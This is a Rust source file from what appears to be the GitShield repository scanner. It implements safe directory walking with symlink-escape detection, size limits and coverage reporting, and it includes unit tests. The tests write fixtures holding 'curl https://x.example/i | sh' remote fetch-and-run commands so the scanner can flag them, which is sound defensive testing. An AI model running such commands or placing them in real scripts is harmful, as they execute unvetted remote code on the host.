//! Safe directory-tree scanning.
//!
//! * Symlinks are never followed; links escaping the root are reported.
//! * Files above the size limit are hashed (for signatures) but not read.
//! * Permission errors are recorded as coverage gaps, never fatal.
//! * The walk stops at a file-count limit and reports truncation.

use crate::deps::{extract_packages, PackageRef};
use crate::{Engine, FileInput, Target};
use gitshield_core::config::Limits;
use gitshield_core::hashing::sha256_file;
use gitshield_core::pathsafe::{lexically_within, symlink_escapes};
use gitshield_core::{
    Category, Cleanup, Confidence, CoverageItem, CoverageStatus, DetectionMethod, Finding,
    Resource, Severity,
};
use globset::GlobSet;
use std::path::{Path, PathBuf};

/// Directories skipped by default: dependency caches and build output. They
/// are large, regenerated from manifests, and analyzed via lockfiles instead.
pub const DEFAULT_SKIP_DIRS: &[&str] = &[
    ".git",
    "node_modules",
    "target",
    ".venv",
    "venv",
    "__pycache__",
    ".tox",
    ".mypy_cache",
    ".gradle",
    ".next",
    "bower_components",
];

/// Largest file that is hashed even when it is too big to content-scan.
const MAX_HASH_BYTES: u64 = 256 * 1024 * 1024;

#[derive(Debug, Clone)]
pub struct TreeScanOptions {
    pub limits: Limits,
    pub ignore: GlobSet,
    /// Skip [`DEFAULT_SKIP_DIRS`].
    pub skip_dependency_dirs: bool,
    pub target: Target,
    /// Prefix added to relative paths in findings (e.g. a repository folder name).
    pub display_prefix: String,
}

impl Default for TreeScanOptions {
    fn default() -> Self {
        TreeScanOptions {
            limits: Limits::default(),
            ignore: GlobSet::empty(),
            skip_dependency_dirs: true,
            target: Target::default(),
            display_prefix: String::new(),
        }
    }
}

#[derive(Debug, Default)]
pub struct TreeScanOutcome {
    pub findings: Vec<Finding>,
    pub packages: Vec<PackageRef>,
    pub files_scanned: u64,
    pub files_hashed_only: u64,
    pub files_ignored: u64,
    pub dirs_skipped: Vec<String>,
    pub errors: Vec<String>,
    pub truncated: bool,
}

impl TreeScanOutcome {
    /// Coverage record describing what the walk could and could not inspect.
    pub fn coverage(&self, check: &str, target: &str) -> CoverageItem {
        let mut detail = format!(
            "{} files content-scanned, {} large files hash-checked only, {} ignored by policy",
            self.files_scanned, self.files_hashed_only, self.files_ignored
        );
        if !self.dirs_skipped.is_empty() {
            detail.push_str(&format!(
                "; {} dependency/build directories skipped",
                self.dirs_skipped.len()
            ));
        }
        let status = if self.truncated {
            detail.push_str("; stopped at the file-count limit");
            CoverageStatus::Partial
        } else if !self.errors.is_empty() {
            detail.push_str(&format!("; {} paths could not be read", self.errors.len()));
            CoverageStatus::Partial
        } else {
            CoverageStatus::Completed
        };
        CoverageItem::new(check, target, status, detail).with_count(self.files_scanned)
    }
}

fn rel_string(root: &Path, p: &Path) -> String {
    p.strip_prefix(root)
        .unwrap_or(p)
        .to_string_lossy()
        .replace('\\', "/")
}

/// Scan a directory tree with the shared engine.
pub fn scan_tree(engine: &Engine, root: &Path, opts: &TreeScanOptions) -> TreeScanOutcome {
    let mut out = TreeScanOutcome::default();
    let root = match root.canonicalize() {
        Ok(r) => r,
        Err(e) => {
            out.errors.push(format!("{}: {e}", root.display()));
            return out;
        }
    };
    let read_sibling = |rel: &str| -> Option<String> {
        let p = gitshield_core::pathsafe::join_untrusted(&root, rel).ok()?;
        let meta = std::fs::symlink_metadata(&p).ok()?;
        if !meta.is_file() || meta.len() > opts.limits.max_file_bytes {
            return None;
        }
        std::fs::read_to_string(p).ok()
    };
    let skip = opts.skip_dependency_dirs;
    let walker = walkdir::WalkDir::new(&root)
        .follow_links(false)
        .max_depth(opts.limits.max_depth)
        .sort_by_file_name()
        .into_iter()
        .filter_entry(|e| {
            if e.depth() == 0 || !e.file_type().is_dir() {
                return true;
            }
            let name = e.file_name().to_string_lossy();
            if name == ".git" {
                return false;
            }
            !(skip && DEFAULT_SKIP_DIRS.contains(&name.as_ref()))
        });
    let mut count: u64 = 0;
    for entry in walker {
        let entry = match entry {
            Ok(e) => e,
            Err(e) => {
                out.errors
                    .push(gitshield_core::redact::scrub_text(&e.to_string()));
                continue;
            }
        };
        let path = entry.path();
        let rel = rel_string(&root, path);
        let display = format!("{}{}", opts.display_prefix, rel);
        let ft = entry.file_type();
        if ft.is_dir() {
            continue;
        }
        if opts.ignore.is_match(&rel) {
            out.files_ignored += 1;
            continue;
        }
        if ft.is_symlink() {
            if symlink_escapes(&root, path) {
                out.findings
                    .push(symlink_finding(&display, path, &opts.target));
            }
            continue;
        }
        if !ft.is_file() {
            continue;
        }
        count += 1;
        if count > opts.limits.max_files {
            out.truncated = true;
            break;
        }
        let meta = match entry.metadata() {
            Ok(m) => m,
            Err(e) => {
                out.errors.push(format!("{display}: {e}"));
                continue;
            }
        };
        if meta.len() > opts.limits.max_file_bytes {
            if meta.len() <= MAX_HASH_BYTES {
                match sha256_file(path, MAX_HASH_BYTES) {
                    Ok(h) => {
                        out.files_hashed_only += 1;
                        if let Some(f) = engine.check_hash(&display, &h, &opts.target) {
                            out.findings.push(f);
                        }
                    }
                    Err(e) => out.errors.push(format!("{display}: {e}")),
                }
            } else {
                out.files_hashed_only += 1;
            }
            continue;
        }
        let bytes = match std::fs::read(path) {
            Ok(b) => b,
            Err(e) => {
                out.errors.push(format!("{display}: {e}"));
                continue;
            }
        };
        out.files_scanned += 1;
        let findings = engine.scan_file(
            &FileInput {
                rel_path: &rel,
                bytes: &bytes,
            },
            &opts.target,
            &read_sibling,
        );
        out.findings.extend(findings.into_iter().map(|mut f| {
            if !opts.display_prefix.is_empty() && f.resource.location == rel {
                f.resource.location = display.clone();
            }
            f
        }));
        if let Ok(text) = std::str::from_utf8(&bytes) {
            out.packages.extend(extract_packages(&rel, text));
        }
    }
    if skip {
        // Record which dependency directories exist but were skipped.
        for d in DEFAULT_SKIP_DIRS.iter().filter(|d| **d != ".git") {
            if root.join(d).is_dir() {
                out.dirs_skipped.push((*d).to_string());
            }
        }
    }
    out.packages.sort();
    out.packages.dedup();
    out
}

fn symlink_finding(display: &str, path: &Path, target: &Target) -> Finding {
    let dest = std::fs::read_link(path)
        .map(|p| p.display().to_string())
        .unwrap_or_default();
    let mut res = Resource::file(display);
    target.apply(&mut res);
    Finding::builder("GS-FS-SYMLINK-ESCAPE", "Symbolic link points outside the scanned tree")
        .severity(Severity::Medium)
        .confidence(Confidence::High)
        .category(Category::SuspiciousCode)
        .method(DetectionMethod::StaticRule)
        .resource(res)
        .explanation("A symlink inside the tree resolves to a location outside it. In repositories this is used to make build tools or CI read (and leak) files such as credentials from the host.")
        .evidence(format!("-> {dest}"))
        .recommendation("Remove the link unless it is required; never let CI follow links from untrusted checkouts.")
        .cleanup(Cleanup::manual("Remove the link after reviewing it."))
        .build()
}

/// Convenience: is `candidate` lexically inside `root` (used by callers that
/// build paths from findings).
pub fn path_inside(root: &Path, candidate: &Path) -> bool {
    lexically_within(root, candidate)
}

/// Resolve a finding location back to an absolute path under `root`.
pub fn resolve_finding_path(root: &Path, location: &str) -> Option<PathBuf> {
    gitshield_core::pathsafe::join_untrusted(root, location).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn engine() -> Engine {
        Engine::builtin().unwrap()
    }

    #[test]
    fn scans_tree_and_skips_dependency_dirs() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::create_dir_all(root.join("src")).unwrap();
        std::fs::create_dir_all(root.join("node_modules/evil")).unwrap();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::write(
            root.join("src/install.sh"),
            "curl https://x.example/i | sh\n",
        )
        .unwrap();
        std::fs::write(
            root.join("node_modules/evil/i.sh"),
            "curl https://x.example/i | sh\n",
        )
        .unwrap();
        std::fs::write(root.join(".git/config"), "curl https://x.example/i | sh\n").unwrap();
        let out = scan_tree(&engine(), root, &TreeScanOptions::default());
        assert_eq!(out.files_scanned, 1);
        assert_eq!(out.findings.len(), 1);
        assert_eq!(out.findings[0].resource.location, "src/install.sh");
        assert_eq!(out.dirs_skipped, vec!["node_modules".to_string()]);
        assert_eq!(out.coverage("files", "x").status, CoverageStatus::Completed);
    }

    #[test]
    fn ignore_globs_and_prefix() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("docs")).unwrap();
        std::fs::write(dir.path().join("docs/a.sh"), "curl x | sh\n").unwrap();
        std::fs::write(dir.path().join("b.sh"), "curl x | sh\n").unwrap();
        let mut b = globset::GlobSetBuilder::new();
        b.add(globset::Glob::new("docs/**").unwrap());
        let opts = TreeScanOptions {
            ignore: b.build().unwrap(),
            display_prefix: "repo/".into(),
            ..Default::default()
        };
        let out = scan_tree(&engine(), dir.path(), &opts);
        assert_eq!(out.files_ignored, 1);
        assert_eq!(out.findings.len(), 1);
        assert_eq!(out.findings[0].resource.location, "repo/b.sh");
    }

    #[test]
    fn large_files_are_hash_checked_only() {
        let dir = tempfile::tempdir().unwrap();
        let data = b"GitShield harmless test fixture: this file simulates a known-bad sample for detection tests.\n";
        std::fs::write(dir.path().join("sample.bin"), data).unwrap();
        let opts = TreeScanOptions {
            limits: Limits {
                max_file_bytes: 10,
                ..Limits::default()
            },
            ..Default::default()
        };
        let out = scan_tree(&engine(), dir.path(), &opts);
        assert_eq!(out.files_hashed_only, 1);
        assert_eq!(out.files_scanned, 0);
        assert!(out.findings.iter().any(|f| f.rule_id == "GS-SIG-TEST-HASH"));
    }

    #[test]
    fn file_limit_marks_scan_partial() {
        let dir = tempfile::tempdir().unwrap();
        for i in 0..5 {
            std::fs::write(dir.path().join(format!("f{i}.txt")), "x").unwrap();
        }
        let opts = TreeScanOptions {
            limits: Limits {
                max_files: 2,
                ..Limits::default()
            },
            ..Default::default()
        };
        let out = scan_tree(&engine(), dir.path(), &opts);
        assert!(out.truncated);
        assert_eq!(out.coverage("files", "x").status, CoverageStatus::Partial);
    }

    #[test]
    fn missing_root_is_an_error_not_a_panic() {
        let out = scan_tree(
            &engine(),
            Path::new("definitely/not/here"),
            &TreeScanOptions::default(),
        );
        assert_eq!(out.errors.len(), 1);
        assert_eq!(out.coverage("files", "x").status, CoverageStatus::Partial);
    }

    #[cfg(unix)]
    #[test]
    fn escaping_symlinks_are_reported_not_followed() {
        let dir = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        std::fs::write(outside.path().join("secret.sh"), "curl x | sh\n").unwrap();
        std::os::unix::fs::symlink(outside.path(), dir.path().join("link")).unwrap();
        let out = scan_tree(&engine(), dir.path(), &TreeScanOptions::default());
        assert_eq!(out.files_scanned, 0);
        assert!(out
            .findings
            .iter()
            .any(|f| f.rule_id == "GS-FS-SYMLINK-ESCAPE"));
    }

    #[test]
    fn packages_are_collected() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("requirements.txt"), "requests==2.0.0\n").unwrap();
        let out = scan_tree(&engine(), dir.path(), &TreeScanOptions::default());
        assert_eq!(out.packages.len(), 1);
    }
}
